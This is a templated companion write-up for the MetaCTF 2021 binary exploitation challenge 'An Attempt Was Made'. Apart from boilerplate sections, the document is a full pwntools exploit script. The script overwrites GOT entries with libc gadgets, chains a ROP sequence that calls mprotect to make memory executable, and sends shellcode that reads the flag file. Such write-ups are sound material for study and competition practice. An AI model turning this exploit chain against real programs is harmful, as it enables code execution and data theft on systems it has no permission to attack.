# An Attempt Was Made

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8CE2D576BC4FABCA`
> Repository: nobodyisnobody/write-ups
> Original path: MetaCtf.2021/pwn/A.Attempt.Was.Made/README.md
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/MetaCtf.2021/pwn/A.Attempt.Was.Made/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** MetaCtf.2021
**Difficulty:** 

## Description

Public metactf.2021 write-up for An Attempt Was Made.

## Concept

Public metactf.2021 write-up for An Attempt Was Made.

## Objective

Reproduce the documented solution for An Attempt Was Made and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

python, pwntools, checksec

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
gadget_add = 0x0000000000401178 # add dword ptr [rbp - 0x3d], ebx ; nop dword ptr [rax + rax] ; ret
gadget_pop = 0x00000000004013f2 # pop rbx ; pop rbp ; mov r12, qword ptr [rsp] ; add rsp, 8 ; ret

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python3
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

gadget_add = 0x0000000000401178 # add dword ptr [rbp - 0x3d], ebx ; nop dword ptr [rax + rax] ; ret
gadget_pop = 0x00000000004013f2 # pop rbx ; pop rbp ; mov r12, qword ptr [rsp] ; add rsp, 8 ; ret

def add_gadget(address, val):
  global gadget_add
  global gadget_pop
  return p64(gadget_pop)+p64(val & 0xffffffff)+p64(address+0x3d)+p64(0)+p64(gadget_add)

exe = ELF('./chall')
libc = ELF('./libc.so.6')
rop = ROP(exe)

host, port = "host.cg21.metaproblems.com", "3030"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

pop_rbp = 0x0000000000401179 # pop rbp ; ret

# libc gadgets
gadget3 = 0x000000000008ff1d # pop rdi ; ret
gadget4 = 0x000000000008ef1b # pop rdx ; ret
gadget5 = 0x0000000000066337 # or esi, edx; movd xmm0, esi; ret;
gadget6 = 0x000000000004f549 # xchg eax, esi; ret;
gadget7 = 0x000000000006991a # mov rax, rbp; pop rbp; ret;
gadget8 = 0x000000000009cfc2 # syscall; ret;

payload = 'A'*0x10+p64(gadget3-libc.symbols['__isoc99_scanf'])+p64(0xdeadcafe)+p64(0xcafebabe)+p64(pop_rbp)+p64(exe.got['__isoc99_scanf']+0x3d)+p64(gadget_add)	# change __isoc99_scanf to gadget3

payload += add_gadget(exe.got['setvbuf'], (gadget7-libc.symbols['setvbuf']))	# change setvbuf to gadget7
payload += p64(pop_rbp)+p64(0x1000)				# set rbp=0x1000
payload += p64(exe.symbols['setvbuf'])+p64(0) 			# set rax = rbp
payload += add_gadget(exe.got['setvbuf'], (gadget6-gadget7))    # change setvbuf to gadget6
payload += p64(exe.symbols['setvbuf'])				# set esi = eax = 0x1000

payload += add_gadget(exe.got['setvbuf'], (gadget4-gadget6))			# change setvbuf to gadget4
payload += p64(exe.symbols['__isoc99_scanf'])+p64(0x404000)+p64(exe.symbols['setvbuf'])+p64(7)		# set rdi = 0x404000 ,  then  set rdx = 7

payload += add_gadget(exe.got['__isoc99_scanf'], (gadget7-gadget3))		# change __isoc99_scanf to gadget7
payload += p64(pop_rbp)+p64(10)+p64(exe.symbols['__isoc99_scanf']) +p64(0)	# set rbp=10  then rax=rbp

payload += add_gadget(exe.got['__isoc99_scanf'], (gadget8-gadget7))		# change __isoc99_scanf to gadget8
payload += p64(exe.symbols['__isoc99_scanf'])  					# syscall  --> mprotect(0x404000, 0x1000, 7)    -->   set bss to RWX

payload += add_gadget(exe.got['__isoc99_scanf'], (gadget3-gadget8))             # change __isoc99_scanf to gadget3
payload += p64(exe.symbols['__isoc99_scanf']) + p64(0)		# set rdi = 0

payload += add_gadget(exe.got['__isoc99_scanf'], (gadget7-gadget3))             	# change __isoc99_scanf to gadget7
payload += p64(pop_rbp)+p64(0x404800)+p64(exe.symbols['__isoc99_scanf']) + p64(0)	# set rbp = 0x404800, then rax = rbp

payload += add_gadget(exe.got['__isoc99_scanf'], (gadget6-gadget7))                     # change __isoc99_scanf to gadget6
payload += p64(exe.symbols['__isoc99_scanf'])						# set rsi = 0x404800

payload += add_gadget(exe.got['__isoc99_scanf'], (gadget4-gadget6))			# change __isoc99_scanf to gadget4
payload += p64(exe.symbols['__isoc99_scanf']) + p64(0x100)				# set rdx = 0x100

payload += add_gadget(exe.got['__isoc99_scanf'], (gadget7-gadget4))                     # change __isoc99_scanf to gadget7
payload += p64(pop_rbp)+p64(0)+p64(exe.symbols['__isoc99_scanf']) + p64(0)		# set rbp = 0 ,  then rax = rbp

payload += add_gadget(exe.got['__isoc99_scanf'], (gadget8-gadget7))                     # change __isoc99_scanf to gadget8
payload += p64(exe.symbols['__isoc99_scanf'])				#  syscall -->  read(0, 0x404800, 0x100)
payload += p64(0x404800)						# jump to our shellcode

p.sendlineafter('bytes?\n', str(len(payload)))

p.send(payload)

# send our shellcode to the ROP, dump flag.txt
shellc = asm(shellcraft.readfile('/chall/flag.txt',1))
p.send(shellc)

p.interactive()
```

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `MetaCtf.2021/pwn/A.Attempt.Was.Made/README.md`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/MetaCtf.2021/pwn/A.Attempt.Was.Made/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
